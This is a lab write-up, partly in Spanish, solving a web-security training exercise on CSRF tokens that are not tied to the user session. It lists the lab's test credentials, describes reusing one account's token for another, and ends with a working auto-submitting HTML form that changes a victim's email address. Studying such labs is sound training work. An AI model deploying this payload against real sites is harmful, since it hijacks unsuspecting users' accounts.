## Lab: 
CSRF where token is not tied to user session

# Objetivo y vulnerabilidad:
This lab's email change functionality is vulnerable to CSRF. It uses tokens to try to prevent CSRF attacks, but they aren't integrated into the site's session handling system.

To solve the lab, use your exploit server to host an HTML page that uses a CSRF attack to change the viewer's email address.

You have two accounts on the application that you can use to help design your attack. The credentials are as follows:
# Herramientas:
-Burp Suite (Proxy y Repeater).
-Exploit server

## Paso a paso
Cómo dice la letra, tenemos 2 cuentas
wiener:peter
carlos:montoya
Probando que podemos hacer, primero nos logueamos con ambas y miramos el proxy de burp.
suponemos que para cambiar un correo, es necesario el token válidod e estar logueado...

¿Qué pasa si cambiamos un correo con un tokken antiguo? No funciona
¿Qué pasa si cambiamos un correo  con el token de otra cuenta? No funciona según el proxy, pero si cambia el correo, lo cual NO es correcto...
Es decir ingresamos con wiener y conseguimos su token
Vamos con carlos y comprobamos si nos sirve el token de wiener.
Como probamos y funcionó, tenemos que realizar la explotación, a travez del exploit server.

1) Ingresamos con Carlos y nos guardamos su token de cambio de correo: email=carlos%40gmail.com&csrf=ITi0nPRbRgSCusqTkgEJLm1HHYQcjVMY
2) Token de Wiener para su cambio de correo: WkxTK4J59odp7Sn5eHz1YklpmUrUMi4I

Y luego en exploite server utilizamos este body para resolver el ejercicio:

<html>
<body>
    <form action="https://0a930003037662cc81f2c7aa00fd0040.web-security-academy.net/my-account/change-email" method="POST">
        <input type="hidden" name="email" value="------@gmail.com">
        <input type="hidden" name="csrf" value="WkxTK4J59odp7Sn5eHz1YklpmUrUMi4I">
        <input type="submit" value="Submit">
    </form>

    <script>
        document.forms[0].submit();
    </script>
</body>
</html>



